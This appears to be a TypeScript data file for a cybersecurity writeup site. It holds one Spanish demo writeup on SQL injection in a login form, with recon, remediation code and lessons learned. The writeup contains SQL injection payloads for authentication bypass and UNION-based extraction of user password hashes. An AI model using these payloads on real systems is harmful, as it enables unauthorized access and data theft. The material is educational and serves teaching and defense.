import type { Writeup } from '@/components/WriteupCard';

// Extended writeup interface with markdown content
export interface WriteupData extends Writeup {
  content: string; // Markdown content
  author?: string;
  references?: string[];
  tools?: string[];
}

// TODO: Replace with actual writeups data
// This will be the main data source for writeups
export const writeups: WriteupData[] = [
  {
    id: 'demo-writeup',
    title: 'Ejemplo de Writeup - SQL Injection',
    description: 'Writeup de demostración que muestra la estructura y formato estándar para documentar vulnerabilidades de SQL injection.',
    category: 'Web Security',
    difficulty: 'Intermediate',
    date: '2024-09-25',
    readTime: '12 min',
    tags: ['SQL', 'Web', 'OWASP', 'Database'],
    author: 'Equipo de Ciberseguridad',
    references: [
      'https://owasp.org/www-community/attacks/SQL_Injection',
      'https://portswigger.net/web-security/sql-injection'
    ],
    tools: ['Burp Suite', 'SQLmap', 'Browser Developer Tools'],
    content: `# Ejemplo de Writeup - SQL Injection

## Resumen Ejecutivo

Durante la evaluación de seguridad de una aplicación web, se identificó una vulnerabilidad crítica de **SQL injection** en el formulario de autenticación. Esta vulnerabilidad permite a un atacante bypasear completamente el sistema de autenticación y potencialmente extraer información sensible de la base de datos.

**Severidad:** Crítica  
**CVSS Score:** 9.1  
**Impacto:** Bypass de autenticación, extracción de datos, compromiso total de la aplicación

## Reconocimiento

### Análisis Inicial

La aplicación presenta un formulario de login estándar con campos de usuario y contraseña. Durante las pruebas iniciales, se observó que:

1. No existe validación de entrada en el lado del cliente
2. Los mensajes de error son verbosos y revelan información sobre la estructura de la base de datos
3. La aplicación no implementa rate limiting

### Identificación del Vector de Ataque

Al probar diferentes tipos de entrada, se identificó que el campo de usuario es vulnerable a SQL injection:

\`\`\`http
POST /login HTTP/1.1
Host: vulnerable-app.com
Content-Type: application/x-www-form-urlencoded

username=admin'&password=test
\`\`\`

**Respuesta del servidor:**
\`\`\`
Error: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''test'' at line 1
\`\`\`

## Explotación

### Bypass de Autenticación

Para bypasear la autenticación, se utilizó el siguiente payload:

\`\`\`sql
username: admin' OR '1'='1' --
password: cualquier_valor
\`\`\`

**Query SQL resultante:**
\`\`\`sql
SELECT * FROM users WHERE username='admin' OR '1'='1' --' AND password='cualquier_valor'
\`\`\`

El comentario \`--\` anula la verificación de contraseña, y la condición \`'1'='1'\` siempre es verdadera.

### Extracción de Datos

Una vez confirmada la vulnerabilidad, se procedió a extraer información usando técnicas de **Union-based SQL injection**:

\`\`\`sql
username: admin' UNION SELECT 1,username,password,4 FROM users --
password: test
\`\`\`

**Datos extraídos:**
\`\`\`
admin:$2y$10$92IXUNpkjO0rOQ5byMi.Ye4oKoEa3Ro9llC/.og/at2.uheWG/igi
user1:$2y$10$TKh8H1.PfQx37YgCzwiKb.KjNyWgaHb9cbcoQgdIVFlYg7B77UdFm
user2:$2y$10$23WjXvW4C7pUOF8AjyB8j.jCqX4RjDmD4cF9Fj2Gh7KlE6Xy8zB3m
\`\`\`

## Post-Explotación

### Escalación de Privilegios

Con las credenciales obtenidas, fue posible:

1. **Acceso administrativo:** Login como admin usando credenciales extraídas
2. **Acceso a panel de administración:** Control total sobre usuarios y configuración
3. **Modificación de datos:** Capacidad de alterar información crítica

### Persistencia

Se identificaron las siguientes técnicas para mantener acceso:

- Creación de cuentas de usuario adicionales
- Modificación de contraseñas existentes
- Inserción de backdoors en la aplicación

## Impacto

### Riesgos Identificados

1. **Bypass completo del sistema de autenticación**
2. **Acceso no autorizado a datos sensibles de usuarios**
3. **Compromiso de la integridad de la base de datos**
4. **Posible escalación a compromiso del servidor**
5. **Violación de regulaciones de protección de datos (GDPR)**

### Escenarios de Ataque

- **Atacante externo:** Acceso completo sin credenciales válidas
- **Insider threat:** Escalación de privilegios desde cuenta limitada
- **Competidor malicioso:** Extracción de datos comerciales sensibles

## Remediación

### Correcciones Inmediatas (Críticas)

1. **Implementar Prepared Statements:**
\`\`\`php
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
$stmt->execute([$username, $password_hash]);
\`\`\`

2. **Validación y sanitización de entradas:**
\`\`\`php
$username = filter_var($username, FILTER_SANITIZE_STRING);
$username = trim($username);
if (strlen($username) > 50) {
    throw new InvalidArgumentException("Username too long");
}
\`\`\`

### Mejoras de Seguridad (Recomendadas)

1. **Web Application Firewall (WAF)**
2. **Rate limiting y CAPTCHA**
3. **Logging y monitoreo de seguridad**
4. **Principio de menor privilegio en base de datos**
5. **Encriptación de datos sensibles**

### Proceso de Testing

1. **Pruebas de regresión:** Verificar que la corrección no rompa funcionalidad
2. **Penetration testing:** Confirmar que la vulnerabilidad está cerrada
3. **Code review:** Revisar todo el código para vulnerabilidades similares

## Línea de Tiempo

- **T+0:** Descubrimiento inicial de la vulnerabilidad
- **T+1 hora:** Confirmación y documentación del exploit
- **T+2 horas:** Extracción de datos de prueba
- **T+4 horas:** Análisis de impacto completo
- **T+6 horas:** Reporte entregado al equipo de desarrollo

## Conclusiones

Esta vulnerabilidad representa un **riesgo crítico** para la organización. La capacidad de bypasear completamente la autenticación y extraer datos sensibles requiere **acción inmediata**.

### Lecciones Aprendidas

1. **La validación de entrada es fundamental** en todas las interfaces públicas
2. **Las consultas SQL parametrizadas** son esenciales para prevenir injection
3. **Los mensajes de error verbosos** pueden facilitar la explotación
4. **El testing de seguridad** debe ser parte integral del desarrollo

### Próximos Pasos

1. Implementar las correcciones inmediatas
2. Realizar auditoría de seguridad completa del código
3. Establecer proceso de desarrollo seguro (SSDLC)
4. Implementar programa de bug bounty para descubrimiento proactivo

---

*Este writeup fue creado con fines educativos para demostrar la estructura y contenido típico de la documentación de vulnerabilidades de seguridad.*`
  }
  // Additional writeups can be added here following the same structure
];

// Available categories for filtering
export const availableCategories = [
  'TryHackMe',
  'HackTheBox',
  'Web Security',
  'Binary Exploitation',
  'Network Security',
  'Active Directory',
  'Red Team',
  'Blue Team',
  'MITRE ATT&CK',
  'Forensics',
  'Malware Analysis',
  'Cloud Security',
  'Mobile Security',
  'Cryptography',
  'Social Engineering',
  'Physical Security',
  'OSINT',
  'Vulnerability Research',
  'Incident Response',
  'Threat Hunting'
] as const;

export type WriteupCategory = typeof availableCategories[number];